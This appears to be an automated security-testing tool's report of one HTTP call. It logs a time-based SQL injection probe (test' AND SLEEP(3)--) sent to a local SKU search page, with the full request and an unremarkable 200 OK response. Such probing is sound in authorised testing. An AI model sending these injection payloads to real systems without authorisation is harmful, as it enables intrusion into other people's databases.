# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EcdkSBwKUcaghvHnxZKz244w61

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test' AND SLEEP(3)--
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (286 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 33
Content-Type: application/x-www-form-urlencoded

search=test%27+AND+SLEEP%283%29--
[info] remote 127.0.0.1:8081 is open
[info] dns: 85ns, connect: 202.47µs, server: 15.295607ms, total: 15.791443ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:286] saved to /home/djx/yakit-projects/temp/http-request-1944135586.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-1648850837.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:18:55 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
